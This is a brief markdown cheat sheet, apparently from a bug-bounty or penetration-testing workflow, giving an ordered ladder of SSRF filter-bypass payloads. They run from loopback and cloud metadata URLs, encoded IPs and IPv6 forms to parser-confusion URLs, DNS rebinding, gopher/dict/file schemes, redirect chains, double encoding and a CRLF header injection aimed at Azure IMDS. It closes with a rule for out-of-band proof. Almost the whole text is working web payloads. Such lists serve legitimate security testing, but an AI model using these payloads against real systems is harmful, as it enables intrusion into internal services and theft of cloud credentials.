# SSRF bypass ladder (try in order, OOB-prove each)

1. Plain: `http://127.0.0.1/`, `http://localhost/`, metadata `http://169.254.169.254/`
2. Encodings: decimal `2130706433`, hex `0x7f000001`, octal `0177.0.0.1`, short `127.1`, `0`
3. IPv6: `[::1]`, `[::ffff:127.0.0.1]`
4. Parser confusion: `http://evil.com@127.0.0.1/`, `http://127.0.0.1#evil.com`, backslash
5. DNS: `127.0.0.1.nip.io`, rebinding (validate-once-then-refetch)
6. Scheme: `file://` (=LFI, classify separately), `gopher://`, `dict://`
7. Redirect chain: allowlisted host 301 -> internal (split root cause from direct-fetch bug)
8. App-layer encoding: base64/double-URL-encode the target so filter and fetcher disagree
9. Header injection: CRLF `%0d%0aHost: 169.254.169.254` (Azure IMDS `Metadata: true`)

OOB gate: DNS-only = Informative. Need HTTP/body/status proof + per-parameter attribution.
